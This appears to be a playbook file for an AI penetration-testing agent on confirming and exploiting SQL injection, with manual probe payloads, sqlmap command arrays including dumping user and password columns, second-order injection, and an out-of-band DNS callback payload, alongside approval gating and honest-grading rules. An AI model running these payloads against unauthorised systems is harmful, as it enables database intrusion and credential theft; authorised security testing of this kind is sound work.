---
name: sqli-playbook
tags: [sqli, injection, sqlmap, database, oob, second-order]
---

# SQL injection playbook

## Manual confirmation first

Before sqlmap, confirm injectability by hand with the http tool:
- baseline: the request with a benign parameter value
- probe: append a single quote / arithmetic (`id=1'`, `id=2-1`) and diff
- boolean: a condition that flips content (`id=1 AND 1=1` vs `1=2`)
- time: `SLEEP(5)` vs `SLEEP(0)` control (see methodology)

Only when the diff is real, escalate to sqlmap - it automates extraction but
fires many requests; the operator's budget pays for them.

## Driving sqlmap in the worker

- `sqli` tool takes a command array: `["sqlmap","-u","<url>","--batch","--level=2","--risk=1"]`
- Start level=1 risk=1. Escalate only when the cheap pass is empty AND the
  manual diff said there is something there.
- POST bodies: `["sqlmap","-u","<url>","--data","x=1&y=2","--batch"]`
- Session files persist in /task - a resumed run reuses them; delete the
  task-side session (files tool) to force a clean re-test.
- It is a RiskWrite tool: this run must be write-enabled or the call is
  refused. When approved, prefer extraction (`--dump -T users -C user,pass`)
  over writes; never `--purge` the target.

## Second-order and out-of-band

- Second-order: inject into endpoint A (e.g. registration), observe the
  payload's effect at endpoint B (profile page). The proxy tool replays both
  legs with the same marker.
- Out-of-band: if an OOB canary is configured for this run, DNS/HTTP
  callbacks (`LOAD_FILE(CONCAT('\\\\',<canary>,'.x'))` on MySQL, `UTL_HTTP`
  on Oracle) prove injection where responses show nothing. Watch for the
  OUT-OF-BAND observation messages.

## Honest grading

Error-based SQL errors in a response are SUSPECTED, not confirmed - some
applications echo DB errors by design with no injectable path. A working
UNION/boolean/time diff is the evidence that upgrades it.
